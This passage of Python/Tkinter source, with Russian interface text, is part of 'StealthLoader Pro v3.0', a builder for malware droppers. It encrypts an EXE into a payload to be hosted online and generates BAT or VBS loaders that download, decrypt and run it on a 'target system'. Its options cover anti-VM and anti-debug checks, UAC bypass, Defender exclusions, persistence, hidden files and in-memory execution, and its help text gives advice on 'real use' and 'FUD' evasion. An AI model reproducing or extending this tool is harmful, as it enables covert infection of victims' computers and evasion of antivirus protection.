        self.create_option_checkboxes(options_frame)
        
        # Секция 3: Дополнительные настройки
        advanced_frame = ttk.LabelFrame(container, text="Дополнительные настройки", padding="15")
        advanced_frame.pack(fill='x', pady=(0, 15))
        
        # Профили настроек
        profile_frame = ttk.Frame(advanced_frame)
        profile_frame.pack(fill='x', pady=5)
        
        ttk.Label(profile_frame, text="Профиль:").pack(side='left', padx=(0, 10))
        
        self.profile_var = tk.StringVar(value="custom")
        
        profiles = {
            "Максимальная скрытность": self.set_max_stealth_profile,
            "Тестовый режим (VM)": self.set_test_profile,
            "Быстрый запуск": self.set_fast_profile,
            "Максимальная персистенция": self.set_persistence_profile,
            "Сбросить": self.reset_profile
        }
        
        for name, func in profiles.items():
            btn = ttk.Button(profile_frame, text=name, command=func, width=20)
            btn.pack(side='left', padx=2)
        
        # Секция 4: Кнопка создания
        action_frame = ttk.Frame(container)
        action_frame.pack(fill='x', pady=10)
        
        ttk.Button(action_frame,
                  text="Создать лоадер",
                  style='Accent.TButton',
                  command=self.create_loader).pack(side='left', padx=(0, 10))
        
        ttk.Button(action_frame,
                  text="Предпросмотр",
                  command=self.preview_loader).pack(side='left')
        
        # Секция 5: Предпросмотр
        preview_frame = ttk.LabelFrame(container, text="Предпросмотр кода", padding="10")
        preview_frame.pack(fill='both', expand=True)
        
        self.preview_text = scrolledtext.ScrolledText(preview_frame, height=15)
        self.preview_text.pack(fill='both', expand=True)
        
    def create_option_checkboxes(self, parent):
        """Создание чекбоксов для всех опций"""
        # Группируем опции по категориям
        categories = {
            "Безопасность": ['anti_vm', 'anti_debug', 'signature_check'],
            "Привилегии": ['uac_bypass', 'check_admin'],
            "Скрытность": ['file_hide', 'obfuscation', 'cleanup', 'memory_exec'],
            "Функциональность": ['defender_exclude', 'persistence', 'network_check'],
            "Дополнительно": ['delay_start', 'decoy_process']
        }
        
        row, col = 0, 0
        max_cols = 2
        
        for category, option_keys in categories.items():
            # Фрейм для категории
            cat_frame = ttk.LabelFrame(parent, text=category, padding="10")
            cat_frame.grid(row=row, column=col, sticky='nsew', padx=5, pady=5)
            
            for option_key in option_keys:
                if option_key in config.OPTIONS:
                    opt = config.OPTIONS[option_key]
                    var = tk.BooleanVar(value=opt['default'])
                    self.options_vars[option_key] = var
                    
                    cb = ttk.Checkbutton(cat_frame, 
                                        text=f"{opt['name']}",
                                        variable=var,
                                        style='Option.TCheckbutton')
                    cb.pack(anchor='w', pady=2)
                    
                    # Подсказка
                    self.create_tooltip(cb, opt['desc'])
            
            col += 1
            if col >= max_cols:
                col = 0
                row += 1
        
        # Настройка сетки
        parent.grid_columnconfigure(0, weight=1)
        parent.grid_columnconfigure(1, weight=1)
        
    def create_tooltip(self, widget, text):
        """Создание всплывающей подсказки"""
        def enter(event):
            x, y, _, _ = widget.bbox("insert")
            x += widget.winfo_rootx() + 25
            y += widget.winfo_rooty() + 25
            
            self.tooltip = tk.Toplevel(widget)
            self.tooltip.wm_overrideredirect(True)
            self.tooltip.wm_geometry(f"+{x}+{y}")
            
            label = ttk.Label(self.tooltip, text=text, 
                             background="#ffffe0", 
                             relief="solid", 
                             borderwidth=1,
                             padding=(5, 2),
                             wraplength=300)
            label.pack()
        
        def leave(event):
            if hasattr(self, 'tooltip'):
                self.tooltip.destroy()
        
        widget.bind("<Enter>", enter)
        widget.bind("<Leave>", leave)
        
    def create_settings_tab(self, notebook):
        tab = ttk.Frame(notebook, padding="20")
        notebook.add(tab, text="Настройки")
        
        container = ttk.Frame(tab)
        container.pack(fill='both', expand=True)
        
        info_text = """
        STEALTHLOADER PRO v3.0 - ADVANCED CUSTOMIZATION
        
        МОДУЛИ КАСТОМИЗАЦИИ:
        
        1. БЕЗОПАСНОСТЬ
           • АНТИ-VM проверки - блокировка на виртуальных машинах
           • АНТИ-отладка - обнаружение отладчиков (OllyDbg, x64dbg)
           • Проверка подписи - контроль целостности payload
        
        2. ПРИВИЛЕГИИ  
           • Обход UAC - автоматическое повышение прав
           • Проверка администратора - требует прав админа
        
        3. СКРЫТНОСТЬ
           • Скрытие файлов - атрибуты +h +s
           • Обфускация - случайные имена переменных
           • Очистка следов - удаление временных файлов
           • In-Memory выполнение - без записи на диск
        
        4. ФУНКЦИОНАЛЬНОСТЬ
           • Исключение в Defender - добавление папки в исключения
           • Автозагрузка - добавление в реестр/планировщик
           • Проверка сети - требуется интернет-соединение
        
        5. ДОПОЛНИТЕЛЬНО
           • Случайная задержка - задержка 2-10 секунд
           • Процесс-приманка - запуск легитимного процесса
        
        ПРОФИЛИ:
        
        • Максимальная скрытность - все проверки включены
        • Тестовый режим - отключены VM проверки
        • Быстрый запуск - минимум проверок
        • Максимальная персистенция - все методы автозагрузки
        
        РЕКОМЕНДАЦИИ:
        
        Для тестирования на VM:
          1. Выберите профиль "Тестовый режим (VM)"
          2. Отключите антивирус на виртуальной машине
          3. Протестируйте все функции
        
        Для реального использования:
          1. Выберите профиль "Максимальная скрытность"
          2. Протестируйте на нескольких системах
          3. Используйте .TXT формат для максимального FUD
        """
        
        text_widget = scrolledtext.ScrolledText(container, wrap='word')
        text_widget.pack(fill='both', expand=True)
        text_widget.insert('1.0', info_text)
        text_widget.config(state='disabled')
        
    def browse_file(self):
        filename = filedialog.askopenfilename(
            title="Выберите EXE файл",
            filetypes=[("EXE files", "*.exe"), ("All files", "*.*")]
        )
        if filename:
            self.file_path.set(filename)
            self.update_status(f"Выбран файл: {os.path.basename(filename)}")
            
    def create_payload(self):
        if not self.file_path.get():
            messagebox.showwarning("Ошибка", "Сначала выберите EXE файл!")
            return
            
        try:
            self.update_status("Создание payload...")
            
            # Шифрование
            self.encryption = EncryptionSystem()
            encrypted_package = self.encryption.encrypt_file(self.file_path.get())
            
            # Создание папки
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_dir = f"payload_{timestamp}"
            os.makedirs(output_dir, exist_ok=True)
            
            # Сохранение payload
            format_type = self.payload_format.get()
            if format_type == 'txt':
                output_file = os.path.join(output_dir, "payload.txt")
            else:
                output_file = os.path.join(output_dir, "payload.bin")
            
            PayloadGenerator.create_payload(encrypted_package, output_file, format_type)
            
            # Сохранение ключей
            key_file = os.path.join(output_dir, "keys.txt")
            with open(key_file, 'w') as f:
                f.write(f"KEY: {encrypted_package['key']}\n")
                f.write(f"IV: {encrypted_package['iv']}\n")
                f.write(f"FORMAT: {format_type}\n")
                f.write(f"ORIGINAL: {encrypted_package['metadata']['original_name']}\n")
                f.write(f"HASH: {encrypted_package['metadata']['hash']}\n")
            
            # Сохранение информации
            self.current_payload = {
                'dir': output_dir,
                'file': output_file,
                'key': encrypted_package['key'],
                'iv': encrypted_package['iv'],
                'format': format_type
            }
            
            # Заполнение полей
            self.key_entry.delete(0, tk.END)
            self.key_entry.insert(0, encrypted_package['key'])
            self.iv_entry.delete(0, tk.END)
            self.iv_entry.insert(0, encrypted_package['iv'])
            
            # Вывод результата
            result = f"""✓ PAYLOAD УСПЕШНО СОЗДАН!

Папка: {output_dir}
Файл: {os.path.basename(output_file)}
Формат: {format_type.upper()}
Размер: {os.path.getsize(output_file):,} байт

КЛЮЧИ (СОХРАНИТЕ!):
KEY: {encrypted_package['key']}
IV: {encrypted_package['iv']}

ИНСТРУКЦИЯ:
1. Загрузите файл на сервер
2. Получите прямую ссылку
3. Перейдите на вкладку "Создать лоадер"
4. Вставьте ссылку и ключи
5. Настройте опции кастомизации
6. Создайте лоадер"""
            
            self.result_text.delete('1.0', tk.END)
            self.result_text.insert('1.0', result)
            
            self.update_status(f"Payload создан: {output_dir}")
            messagebox.showinfo("Успех", f"Payload создан в папке:\n{output_dir}")
            
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось создать payload:\n{str(e)}")
            self.update_status("Ошибка создания payload")
            
    def test_url(self):
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showwarning("Ошибка", "Введите URL для теста!")
            return
            
        try:
            self.update_status("Тестирование URL...")
            
            # Простой тест URL
            import urllib.request
            req = urllib.request.Request(
                url,
                headers={'User-Agent': 'Mozilla/5.0'}
            )
            
            with urllib.request.urlopen(req, timeout=10) as response:
                if response.status == 200:
                    content = response.read(500).decode('utf-8', errors='ignore')
                    
                    # Проверка на наличие данных
                    if any(c in content for c in ['{', '[', 'base64', 'ENCRYPTED']):
                        messagebox.showinfo("Успех", "URL доступен и содержит данные!")
                        self.update_status("URL тест пройден")
                    else:
                        messagebox.showwarning("Внимание", 
                            "URL доступен, но данные не найдены.\n"
                            "Убедитесь что это правильный файл payload.")
                        self.update_status("URL доступен, но данных нет")
                else:
                    messagebox.showerror("Ошибка", f"HTTP статус: {response.status}")
                    self.update_status(f"URL недоступен: {response.status}")
                    
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось проверить URL:\n{str(e)}")
            self.update_status("Ошибка тестирования URL")
            
    def create_loader(self):
        url = self.url_entry.get().strip()
        key = self.key_entry.get().strip()
        iv = self.iv_entry.get().strip()
        loader_type = self.loader_type.get()
        
        # Проверки
        if not url:
            messagebox.showwarning("Ошибка", "Введите URL payload!")
            return
            
        if not key or not iv:
            messagebox.showwarning("Ошибка", "Введите ключ и IV!")
            return
            
        # Сбор опций
        options = {}
        for opt_key, var in self.options_vars.items():
            options[opt_key] = var.get()
        
        try:
            self.update_status("Создание лоадера...")
            
            if loader_type == "bat":
                code = AdvancedLoaderGenerator.generate_bat_loader(url, key, iv, options)
                extension = "bat"
                loader_name = "BAT"
            else:
                code = AdvancedLoaderGenerator.generate_vbs_loader(url, key, iv, options)
                extension = "vbs"
                loader_name = "VBS"
            
            # Сохранение файла
            filename = f"loader_{Utilities.generate_random_string(8)}.{extension}"
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(code)
            
            # Сохранение конфигурации
            config_file = f"{filename}.config.json"
            with open(config_file, 'w', encoding='utf-8') as f:
                json.dump({
                    'url': url,
                    'key': key,
                    'iv': iv,
                    'type': loader_type,
                    'options': options,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)
            
            # Информация
            enabled_options = [k for k, v in options.items() if v]
            disabled_options = [k for k, v in options.items() if not v]
            
            info = f"""✓ {loader_name} ЛОАДЕР СОЗДАН!

Файл: {filename}
Конфиг: {config_file}
Размер: {len(code):,} байт

ВКЛЮЧЕННЫЕ ОПЦИИ ({len(enabled_options)}):
{', '.join(enabled_options)}

ОТКЛЮЧЕННЫЕ ОПЦИИ ({len(disabled_options)}):
{', '.join(disabled_options)}

ИНСТРУКЦИЯ:
1. Запустите {filename} на целевой системе
2. Лоадер проверит условия (права, VM и т.д.)
3. Скачает и расшифрует payload
4. Выполнит его в соответствии с настройками

СОВЕТЫ:
• Протестируйте на VM с отключенными анти-VM проверками
• Для реального использования включите все проверки
• Сохраните конфиг файл для воссоздания лоадера"""
            
            self.preview_text.delete('1.0', tk.END)
            self.preview_text.insert('1.0', code)
            
            messagebox.showinfo("Успех", f"{loader_name} лоадер создан!\n\nФайл: {filename}")
            self.update_status(f"Лоадер создан: {filename}")
            
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось создать лоадер:\n{str(e)}")
            self.update_status("Ошибка создания лоадера")
            
    def preview_loader(self):
        url = self.url_entry.get().strip()
        key = self.key_entry.get().strip()
        iv = self.iv_entry.get().strip()
        loader_type = self.loader_type.get()
        
        if not url or not key or not iv:
            messagebox.showwarning("Ошибка", "Заполните URL, ключ и IV!")
            return
            
        # Сбор опций
        options = {}
        for opt_key, var in self.options_vars.items():
            options[opt_key] = var.get()
        
        try:
            self.update_status("Генерация предпросмотра...")
            
            if loader_type == "bat":
                code = AdvancedLoaderGenerator.generate_bat_loader(url, key, iv, options)
            else:
                code = AdvancedLoaderGenerator.generate_vbs_loader(url, key, iv, options)
            
            self.preview_text.delete('1.0', tk.END)
            self.preview_text.insert('1.0', code)
            self.update_status("Предпросмотр сгенерирован")
            
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось сгенерировать предпросмотр:\n{str(e)}")
            self.update_status("Ошибка генерации предпросмотра")
            
    def set_max_stealth_profile(self):
        """Профиль максимальной скрытности"""
        for opt_key in config.OPTIONS:
            if opt_key in self.options_vars:
                self.options_vars[opt_key].set(True)
        
        # Отключаем VM проверки для тестирования
        if 'anti_vm' in self.options_vars:
            self.options_vars['anti_vm'].set(True)
            
        self.update_status("Установлен профиль: Максимальная скрытность")
        
    def set_test_profile(self):
        """Профиль тестового режима (для VM)"""
        # Включаем основные функции
        for opt_key in ['check_admin', 'uac_bypass', 'defender_exclude', 
                       'persistence', 'memory_exec', 'signature_check']:
            if opt_key in self.options_vars:
                self.options_vars[opt_key].set(True)
        
        # Отключаем VM и анти-отладку для тестирования
        if 'anti_vm' in self.options_vars:
            self.options_vars['anti_vm'].set(False)
        if 'anti_debug' in self.options_vars:
            self.options_vars['anti_debug'].set(False)
            
        self.update_status("Установлен профиль: Тестовый режим (VM)")
        
    def set_fast_profile(self):
        """Профиль быстрого запуска"""
        # Минимум проверок
        for opt_key in self.options_vars:
            self.options_vars[opt_key].set(False)
        
        # Включаем только самое необходимое
        if 'check_admin' in self.options_vars:
            self.options_vars['check_admin'].set(True)
        if 'memory_exec' in self.options_vars:
            self.options_vars['memory_exec'].set(True)
            
        self.update_status("Установлен профиль: Быстрый запуск")
        
    def set_persistence_profile(self):
        """Профиль максимальной персистенции"""
        for opt_key in self.options_vars:
            self.options_vars[opt_key].set(False)
        
        # Включаем все что связано с персистенцией
        for opt_key in ['persistence', 'defender_exclude', 'file_hide', 
                       'check_admin', 'uac_bypass']:
            if opt_key in self.options_vars:
                self.options_vars[opt_key].set(True)
                
        self.update_status("Установлен профиль: Максимальная персистенция")
        
    def reset_profile(self):
        """Сброс к значениям по умолчанию"""
        for opt_key, opt_data in config.OPTIONS.items():
            if opt_key in self.options_vars:
                self.options_vars[opt_key].set(opt_data['default'])
                
        self.update_status("Профиль сброшен к значениям по умолчанию")
        
    def toggle_password(self, entry):
        current = entry.cget('show')
        entry.config(show='' if current == '*' else '*')
        
    def update_status(self, message):
        timestamp = datetime.now().strftime('%H:%M:%S')
        self.status_var.set(f"[{timestamp}] {message}")
        self.root.update()

# ===== ЗАПУСК =====
def main():
    # Проверка библиотек
    try:
        from Crypto.Cipher import AES
    except ImportError:
        print("ERROR: Установите зависимости: pip install pycryptodome")
        input("Нажмите Enter для выхода...")
        return
        
    # Запуск GUI
    root = tk.Tk()
    app = AdvancedStealthLoaderGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()
